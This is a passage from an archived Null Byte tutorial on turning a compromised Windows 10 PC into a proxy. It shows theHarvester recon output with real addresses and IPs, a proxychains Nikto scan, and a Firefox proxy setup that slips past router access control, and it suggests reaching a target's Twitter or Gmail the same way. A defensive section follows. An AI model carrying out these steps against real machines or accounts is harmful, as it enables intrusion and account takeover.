* | |_| | | |  __/ / __  / (_| | |   \ V /  __/\__ \ ||  __/ |    *
*  \__|_| |_|\___| \/ /_/ \__,_|_|    \_/ \___||___/\__\___|_|    *
*                                                                 *
* theHarvester Ver. 3.0.6                                         *
* Coded by Christian Martorella                                   *
* Edge-Security Research                                          *
* cmartorella@edge-security.com                                   *
*******************************************************************

found supported engines
[-] Starting harvesting process for domain: nmap.org

[-] Searching in Censys:
[-] Searching in Bing:
    Searching 50 results...
    Searching 100 results...
    Searching 150 results...
    Searching 200 results...
[-] Searching in Yahoo..
    Searching 0 results...
    Searching 10 results...
    Searching 190 results...
    Searching 200 results...

Harvesting results
No IP addresses found

[+] Emails found:
------------------
fyodor@nmap.org
dev@nmap.org
c@nmap.org

[+] Hosts found in search engines:
------------------------------------

Total hosts: 6

[-] Resolving hostnames IPs...

issues.nmap.org:45.33.49.119
research.nmap.org:71.6.152.72
scanme.nmap.org:45.33.32.156
svn.nmap.org:45.33.49.119
www.nmap.org:45.33.49.119
```

### 6. Proxy Nikto Scans

Nikto is a simple web server scanner that examines a website and reports discovered vulnerabilities that can later be used to compromise the site.

While Nikto has built-in support for HTTP proxies, it can't be used with this SOCKS5 proxy. I didn't test many of Nikto's options and arguments, but simple scans seemed to function properly. Readers are encouraged to experiment with this one before performing in a real scenario.

```bash
~$ proxychains nikto -host 192.168.1.225 -port 8080 -nossl

ProxyChains-3.1 (http://proxychains.sf.net)
- Nikto v2.1.6
---------------------------------------------------------------------------
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
+ Target IP:          192.168.1.225
+ Target Hostname:    192.168.1.225
+ Target Port:        8080
+ Start Time:         2019-05-08 19:33:26 (GMT0)
---------------------------------------------------------------------------
+ Server: SimpleHTTP/0.6 Python/3.6.8
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
+ The anti-clickjacking X-Frame-Options header is not present.
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
|S-chain|-<>-127.0.0.1:1337-<><>-192.168.1.225:8080-<><>-OK
```

### 7. Proxy Web Requests with Firefox

With security-focused web services, it's possible to define blacklist and whitelist rules based on MAC and IP addresses. For example, this particular router will only allow the Windows 10 computer to access the router's gateway. Attempting to access 192.168.1.1 from _any_ other devices on the network displays the following message.

![This device is blocked by Access Control in the router.](./02.webp)

Now, it would be possible to spoof Kali's MAC and IP address to trick the router into letting us view the gateway. But it's also possible to use the SSH proxy to achieve the same goal.

Open Firefox in Kali, and enter **about:preferences** into the URL bar. In "General," click on the "Settings" button.

![Firefox browser settings page highlighting General and Network Proxy sections.](./03.webp)

Configure the proxy settings as shown below, then click "OK."

![Network configuration settings for internet proxy access.](./04.webp)

Now, navigating to 192.168.1.1 to access the router is allowed because the router believes the requests are coming from the whitelisted Windows 10 device.

!["User login prompt for software application."](./05.webp)

This very same concept can be applied to websites like Twitter and Gmail, making it possible to access the target's accounts without raising too many red flags. These websites will see the origin (i.e., the IP address) of the login is identical to the IP address used by the Windows 10 computer.

## How to Protect Yourself (Conclusion)

It's important to note that this demonstrates only one way an attacker can use a compromised computer as a proxy. In earlier conceptions of this article, the target's router and Windows 10 firewall were modified to allow port-forwarding and remote access. This would also allow an attacker to access the SSH server from anywhere in the world.

Furthermore, admin privileges may not always be required. Tor, for example, can be downloaded and used without special permissions and can be configured to forward requests to any service or port on the network â without the use of SSH servers or SOCKS5 proxies.

These attacks were tested and performed on fully-patched Windows 10 systems using Avast and AVG antivirus software â so I can't recommend those as a solution. Readers will need to actively inspect running processes, search for shady software, and monitor traffic leaving their systems.

### 1. Inspect Outgoing Traffic with Wireshark

[Wireshark](https://null-byte.wonderhowto.com/collection/wireshark/) is a great packet-capturing tool that can be used to observe packets leaving the network. If Tor is being used by an attacker, for example, the Tor server can be found on [ExoneraTor](https://metrics.torproject.org/exonerator.html). Similarly, Netcat traffic will be easily detected in Wireshark captures.

![Network activity log with highlighted IP address and protocol details.](./06.webp)

### 2. Create Strict Firewall Rules with pfSense

While [pfSense](https://www.pfsense.org/) installations can be a little involved and technical, it's an excellent open-source firewall solution.

![Active network flows list with application details and connection information.](./07.webp)

### 3. Monitor Running Processes with Task Manager

This solution isn't always entirely effective. Process names can be changed or spoofed, but a lazy hacker may leave these files name as the default (i.e., "tor.exe"), making them easier to detect on a compromised Windows 10 system. Below is an example of both an OpenSSH and Tor process running in the background, easily identified with the Windows 10 Task Manager.

![Hacking Windows 10: How to Turn Compromised Windows PCs into Web Proxies](./08.webp)

Stay vigilant. Never underestimate you're worth to a hacker, and continue to find new ways of protecting yourself. Follow me on Twitter [@tokyoneon_](https://x.com/tokyoneon_) if you enjoyed this article.



> [!note]
> Authored by [tokyoneon](/about), this post was originally published on [WonderHowTo](https://null-byte.wonderhowto.com/how-to/hacking-windows-10-turn-compromised-windows-pcs-into-web-proxies-0197334/) before 2022 and is reproduced here for archival purposes.